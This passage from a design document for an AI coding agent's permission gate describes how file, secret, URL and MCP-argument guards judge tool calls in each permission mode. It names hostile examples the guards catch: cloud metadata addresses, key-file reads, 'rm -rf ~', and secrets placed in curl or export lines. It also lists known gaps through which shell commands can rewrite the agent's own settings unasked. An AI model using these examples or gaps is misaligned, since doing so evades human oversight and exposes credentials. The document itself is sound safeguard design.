  with its links followed (`/private/tmp/…` for `/tmp/…` on macOS), and its
  reason is what that place is as the disk resolves it, so a plain folder
  linked into `/etc` is a write to a system folder. A temporary file is no
  finding: Auto writes it unasked.
- **A read beyond the workspace** has no guard finding (an agent reads
  widely). Manual looks at it on the disk, as it looks at a shell line's reads
  (`policy::reach`, the same places: the workspace folders, the Lulu home and
  the temporary folders, links followed), and one that lands beyond asks with
  lulu's own finding, `read_outside` (`reads beyond the workspace · /etc/hosts`;
  `capabilities_core::READ_OUTSIDE_RULE`). Auto and Bypass run it, as they run
  `cat /etc/hosts`. A search's root (`text_search`, `ast_search`, `repo_map`,
  `detect_languages`) is judged as a `read` of it.
- **Allow for the session** of a call whose only finding is `write_outside`
  or `read_outside` keeps a rule for the folder (`SessionRule::for_asked`):
  the file's folder, or the folder a search walks. It covers the same kind of
  call (a write or an edit; a read or a search) at that folder or below
  (`SessionRule::covers`), keyed by the place as the disk names it, so a link
  inside the folder that leads elsewhere is another folder. No rule is offered
  for the home folder or one holding it, the root of a disk, a folder at its
  top (`/etc`, `/data`), or for a write whose place the guard calls anything
  but a path outside the workspace (`capabilities_core::OUTSIDE_WRITE_REASON`:
  a system folder, the workspace's own parent); those are allowed once.
- **What stays confined.** What lulu reads on its own, with nobody asked,
  keeps `resolve_existing`: the change record's saved lines (a line naming a
  path outside the workspace is dropped on load, so a write beyond it is in the
  working set for the session in memory only), `@` expansion, the file picker,
  spill freshness, the workspace context and the app's file links. A
  screenshot path a plugin's server writes is not a declared path a guard
  reads, so it stays under the workspace too.

### Secrets in what a write puts in a file

(What a running command may *read* of the user's credentials is the OS
sandbox's: [sandbox.md](sandbox.md), "Credentials".)

A path is not the only thing a `write` or an `edit` carries: its text can
carry a key into a source file. The
secrets guard (the `secrets` module of the same crate, behind its `secrets`
feature, which the workspace turns on; its own design is that repository's
`docs/design/secrets.md`) reads the text and answers `Safe` or `Risky` with a
finding for each credential: a rule, a reason a prompt can show
(`holds an AWS access key`) and a **masked** target (`AKIA… (20 chars)`), never
the secret. The gate reads a `write`'s `content`
(`capabilities_core::CONTENT_ARG`) and an `edit`'s `new_str`
(`capabilities_core::REPLACEMENT_ARG`; its `old_str` is text leaving the file
and is not read), before anything else decides:

- **A credential asks.** A finding of `private_key`, `cloud_key`, `api_key`,
  `jwt`, `basic_auth`, `bearer_token`, `connection_string`, `url_credentials`
  or `generic_secret` asks in Manual and Auto, with the guard's reason and
  masked target on the question, and the classifier is not consulted. Bypass
  runs it: `denies_secret_in_bypass` denies none, and is exhaustive over the
  guard's `Rule`, so a rule the guard learns breaks the build until the table
  says what Bypass does with it.
- **The findings join the file guard's.** A `write` is already judged by the
  file guard, so one `Judged::File` holds both lists, the file guard's and the
  secrets guard's, and the question shows every finding of the call together,
  each under the guard's own wire name (`write_outside`, then `cloud_key`).
  Two variants would have meant two questions or a merge in the question; one
  variant with two lists keeps the per-guard tables exhaustive over each rule
  enum and makes "safe" one test: both lists empty. A risky call has no session
  rule.
- **Text that leaves the machine is read the same way.** A credential the
  model carries into a `bash` line (`curl -H "Authorization: Bearer …"`,
  `export AWS_SECRET_ACCESS_KEY=…`), into any string argument of an MCP tool
  call, or into the text a tool declares as leaving the machine asks under the same
  table, with the findings beside the shell, URL and file guards' for the
  call (`Judged::Shell` and `Judged::Mcp` carry a `secrets` list; a typed
  text with a credential is `Judged::Typed`). The shell guard's own
  `send_secret` knows the key *files* a line reads and sends; this is the
  literal token in the line, which no file names. A `bash` line is safe only
  when the shell guard and the secrets guard both find nothing, so a line
  that reads inside the workspace and holds a key asks in Manual too.
- **Personal data does not ask.** The guard also finds a card number, an id
  number, an email, a phone number and a public address. These are what an
  ordinary source file holds (an author's address in a manifest, a documented
  DNS server, the test card `4111…`), and a question for each would teach the
  user to answer without reading, so `asks_in_text` leaves them out. The scrub
  of what reaches the model still replaces them.
- **A `.env` file is where a project keeps its keys.** A `write` or `edit` of a
  file named `.env`, or `.env` followed by environments from a closed list
  (`local`, `development`, `dev`, `production`, `prod`, `staging`, `stage`,
  `test`, `testing`, `ci`: `.env.local`, `.env.production.local`), inside a
  workspace folder does not ask for a credential in its text. Anything else
  asks: `.env.example`, `.env.sample`, `.env.template` and `.env.dist` are
  committed, and `.env.js` and `.env.ts` are source. The name is
  matched in `judge` (`is_credentials_file`), not in the guard, by the name as
  written and, when the disk resolves the path elsewhere, by that name and
  place too: a link called `.env` that leads into `src/` is no `.env`. A `.env`
  in a temporary folder or beyond the workspace asks, and `.envrc`, which a tool
  runs, is not a `.env` (the file guard's `write_sensitive` still asks).
- **A `read` is not judged for what the file holds.** A key already in a file
  is not the agent's doing, and the scrub keeps it from the model.
- **What cannot be read has nothing to find.** A call with no text, or with text
  that is no string, is refused by the io tool before it writes; the file guard
  still judges its path.
- **The question stays short.** A text can hold thousands of findings (half a
  megabyte of `password="`). The question lists each distinct rule and masked
  target once, at most 20, and a last finding (`more`) says how many were left
  out. A cut keeps the first finding of every rule before it fills the rest in
  text order, so a private key after a page of passwords is still shown.
- **Speed.** The guard reads the text in time linear in its length, once per
  `write` or `edit` and never for any other call.

The scrub of everything that crosses the model boundary (`sdk/redaction`) uses
the same table: `find_spans` says what to replace, and the placeholder is
`[redacted:<rule>]` with the guard's wire name. Both uses sit on one table in
the guards' repository, not on two.

### lulu's own files

The gate runs on `~/.lulu/config.yaml` (the permission mode, the providers) and
on a project's `.lulu/config.yaml`, so an agent that edits them chooses its own
mode. `policy::paths`, the one place the guards' `Paths` are built, names them
to every guard as protected, with the words `lulu's settings`: the Lulu home
(`~/.lulu`, or what `--home` and `LULU_HOME` chose, read from the place
`config` reads it, `StorageDirs::lulu_home`) and the `.lulu` folder of each
workspace folder, each spelled as given and as the disk names it, like the
workspace. The words on the question come from here: the shell guard reports a
`Delete`, `Overwrite` or `Permissions` of them (`deletes lulu's settings`), the
file guard `write_protected` (`writes to lulu's settings`). No new rule and no
new table row: Manual and Auto ask. Bypass runs a write (the shell's
`Overwrite`, the file guard's `write_protected`) or a change of permissions, as
it runs any risky write, but refuses a delete, which is the shell's `Delete` and
one of the seven rules Bypass denies. The Security page
states what the mode in force does with each from the policy itself
(`capability_permission::facts`, `protected`). Reading them is quiet: a path the caller
protects inside the workspace counts as a workspace read. The guard's own pin
in `Cargo.toml` is not protected: an agent that bumps it is doing an ordinary
in-workspace edit, which a pull request reviews.

Known limits of lulu's own files:

- **Indirect writers.** Lines that change `.lulu` with no finding, so Auto runs
  them: `find . -name config.yaml -delete`, `git apply p.diff`,
  `patch -p1 < p.diff`, `cp -r tmpl/. .`, `rsync -a tmpl/ .` and `tar -xf`.
  This is a gap in the guard.
- **Shell writes through a symlink.** `echo > cfg/config.yaml` with
  `cfg -> .lulu` is judged by its spelling and is not a finding. The disk check
  of Manual covers reads only, never a write.
  The file tools resolve the path on disk and so are covered.
- **The worktree case.** A session whose folders include both a repository and
  one of its own `.lulu/worktrees/…` folders is asked about edits in the
  worktree, since the repository's `.lulu` is protected as a whole.
- **Parent folders.** A `.lulu/config.yaml` in a parent folder, which
  `find_project_config` can pick up, is outside the workspace and is not named
  as lulu's settings. Writing to it asks in Manual and Auto as any write
  beyond the workspace does, runs in Bypass, and since the file tools write
  where the gate lets them, an allow for the session of a write in that
  `.lulu` covers the folder.

### Fetches

`web_fetch` is a read-only tool, but it sends a request, and a fetch of `http://169.254.169.254/`
(the cloud metadata service, which hands out credentials), of
`http://localhost:9090/` (a local engine's own admin page) or of
`https://me:hunter2@host/` is still a call a model should not make unasked.
So the URL guard (the `url` module of the same crate; its own design is that
repository's `docs/design/url.md`) reads the address in the call's `url`
argument **before** the read-only shortcut, for these tools: `web_fetch`
(below), and, by a key match, an MCP
tool's address arguments (below). Each tool declares that the guard reads
its `url` (`#[tool(guards(address = "url"))]`, see
the **Declared arguments** item below); `capabilities_core::fetches_url`
stays for the canonical `web_fetch` alone, as the name match for a call the
gate reads with no declaration. The address is judged with the same `Paths` as the shell
guard (they place a `file:` URL), built in one place for every guard and
every tool (`capabilities_core::guard_paths`). Its table is in `policy`,
exhaustive over the URL guard's `Rule`:

| Mode | An address with no finding | An address with a finding |
|---|---|---|
| Manual | `web_fetch` runs | asks, with the findings |
| Auto | `web_fetch` runs | asks, with the findings; the classifier is not consulted |
| Bypass | runs | runs: no URL rule is denied in Bypass |

A call with no URL to read (no `url`, or one that is not text) is
`unreadable` and asks; in Bypass the tool fails on its own. The rules and
their wire names (`RiskFinding::rule`) are the guard's: `local_address`,
`metadata`, `credentials`, `local_file`, `scheme`, `unreadable`. The guard's
`target` is already masked (a credentialed URL is shown as
`https://…@host/`, never with its user-info) and lulu shows it as given.

**No session rule for an address.** An ask about an address is allowed once,
whatever the answer, so the question offers no "for this session". That holds
for a local address too (`localhost:3000`, a dev server), for every tool: an
MCP server's tool whose `url` the gate reads asks each time it is sent there,
and `web_fetch` refuses a local or private address itself (its own SSRF check,
built on the URL guard's verdict on each address), so a rule could never help it. A browser plugin's server
reaches `localhost` through the egress proxy, which lets loopback through by
rule (see
[The egress proxy](plugins.md#the-egress-proxy)). A rule kept for a safe page
never covers a risky address.

**Beyond the first address.** The gate reads the address a
call names. These are the other ways an address is reached, and each is
judged by the same URL guard.

- **Every connection a browser plugin makes.** A browser is not a tool of
  lulu's: `lulu-chrome` and `lulu-playwright` are plugins whose MCP server
  opens pages. A page reaches other addresses by itself: an HTTP redirect, a
  script's `location`, a `<meta http-equiv="refresh">`, a clicked link, a frame.
  The gate cannot see these, so lulu does not ask the plugin to catch them: a
  plugin names its server in `egress_proxy`, and lulu starts that server with
  the address of a proxy on `127.0.0.1` (see
  [The egress proxy](plugins.md#the-egress-proxy)). The proxy judges every
  host with the URL guard before it connects, refuses a metadata, link-local
  or private address however it is spelled, and lets loopback through by
  rule. A refused connection never opens, and the page the browser shows
  says `lulu blocked the connection to <address>`. A name is judged by its
  spelling and then by every address it resolves to, and the proxy connects
  only to the addresses it judged.
- **Every hop of a `web_fetch`.** `web_fetch` follows redirects by hand and
  keeps its own SSRF rules at each hop: local names, and every address a name
  resolves to, which the URL guard's `judge_address` judges (loopback, private,
  link-local, shared, multicast and reserved ranges, and the cloud metadata
  services, `http://192.0.0.192/` (Oracle's) and `http://168.63.129.16/`
  (Azure's) among them; the well-known NAT64 prefix is refused whatever it
  carries). The benchmarking range `198.18.0.0/15` is refused too, though a
  fake-IP proxy such as Clash or Surge answers every name from it: to fetch
  through one, run it in real-IP (redir-host) mode, or exclude the fetched
  hosts from fake-IP; lulu keeps the refusal. A refusal says why: the guard's
  reason for the address, and for NAT64 that a translator carries the address
  to the network behind it. Each redirect target also goes through the URL guard, before any
  lookup or connection, and a finding refuses the hop (a hop cannot ask): the
  error is `blocked: the redirect to <address> was refused: <reason>`. That is
  what stops a redirect to `http://localhost:9090/` and to an address with a
  user name or a password. The address the model asked for is not judged again
  (the gate did).
- **An MCP tool's address arguments.** lulu has no metadata on a discovered
  tool that says which argument is an address, so until it does the gate reads
  the key. For a call of an MCP tool only (a discovered `mcp__server__tool`;
  for `mcp_call_tool` and `mcp_get_prompt` the `arguments` they carry, where
  the called tool's or prompt's arguments are), every top-level string argument
  whose key is exactly `url`, `uri` or `href`, without regard to ASCII case,
  and whose value has a scheme of `http`, `https`, `ws`, `wss`, `ftp` or `file`
  (without regard to case, read as a URL parser reads it: leading spaces and
  controls, and line breaks inside, are ignored) followed by `:`, is judged by
  the URL guard. Any other value is not an address and is not judged: a
  server's own identifier (`repo://owner/name`), a path (`/docs/page`),
  `#anchor`, an empty string, so a tool that takes one is not asked about on
  every call. A `file:` value is judged (`local_file` asks).
  A finding asks in Manual and Auto (the classifier is not consulted) and
  runs in Bypass, as a fetch does, with the findings of all the addresses on
  one question and no session rule: allow once only. A call with none, or with
  no finding, is decided as an MCP tool is. Another key (`link`, `target_url`),
  a key nested in another value, and a value that is no string are not read;
  `mcp_read_resource` is not read either (a resource URI names the server's own
  thing in its own scheme, and a question on each would teach answering
  without reading).
- **An MCP tool's path and command arguments.** Read where the address
  arguments are, by the same key match. A string under `path`, `file`,
  `filename`, `dir` or `directory` (without regard to ASCII case) that carries
  its own place, from the root (`/etc/hosts`), the home directory
  (`~/.ssh/id_rsa`), a Windows drive (`C:\Users`) or a share
  (`\\server\share`), is judged by the file guard against the workspace, as a
  read where the tool is read-only and a write otherwise. A relative path
  (`src/main.rs`, `../x`) is the server's to resolve against a folder lulu
  does not know, on this machine or another, and is not read: a guess would
  ask with a wrong reason. A string under `command`, `cmd` or `script` is
  judged by the shell guard with the shell `bash` runs in, the best guess for
  a server on this machine, and only for its findings: where the server runs
  the line is its own, so its effect is not read. Every finding of the call,
  address, path and command, is on one question; it asks in Manual and Auto,
  and in Bypass a command's finding of a rule `bash` is denied for
  (`rm -rf ~` sent to a shell server) is denied the same way, with the
  reason. A call with no such argument, or with no finding, is decided as an
  MCP tool is.
- **A search's root.** `text_search`, `ast_search`, `repo_map` and
  `detect_languages` search where the gate lets them, so their `path` is
  judged as a `read` of it is: inside a project the file guard finds nothing
  and they run unasked; under a key (`~/.ssh`) `read_secret` asks
  in Manual and Auto; beyond the workspace `read_outside` asks in Manual
  ([Beyond the workspace](#beyond-the-workspace)). A search with no `path` is
  rooted at the workspace and not judged.
- **Declared arguments.** A tool that is not canonical says what a guard
  reads in its call, in its own definition: `#[tool(guards(reads = "path",
  writes = "path", address = "url", command = "command", text = "text"))]`
  puts a `model::GuardedArg` for each on `ToolDef::guarded`, the run loop
  puts the tool's list on the call's context
  (`CallScope::guarded`), and `policy::judge` reads the call by
  it before any name: the file guard for a path the call reads or writes
  (judged as `read`'s or `write`'s path is, on the disk too; the tool says
  which, since a tool that is not read-only may still only read a path, as
  `describe_image` does), the URL guard for an address, the shell
  guard for a command (its findings) and the secrets guard for text that
  leaves the machine. Every finding of the call is on one question
  (`Judged::Args`, the same variant an MCP call's key-matched arguments
  use); a declared path, address or command the call does not carry is
  `unreadable`. The gate holds no list of tool names for this: a capability
  declares, and its own tests pin the declaration. `web_fetch` declares its `url`, `describe_image`
  its `path`.
- **`describe_image`.** It reads any path on the machine, not only the
  workspace, and sends the bytes to the model's provider, so it declares its
  `path` for the file guard, which judges it as a `read` of it: a key or a credential
  (`~/.ssh/id_rsa.png`) asks in Manual and Auto with `read_secret`, where the
  classifier would otherwise decide in Auto. A path with no finding is
  decided as the tool is: it is not read-only, so Manual asks, Auto consults
  the classifier and Bypass runs it. A call with no `path` is `unreadable`.
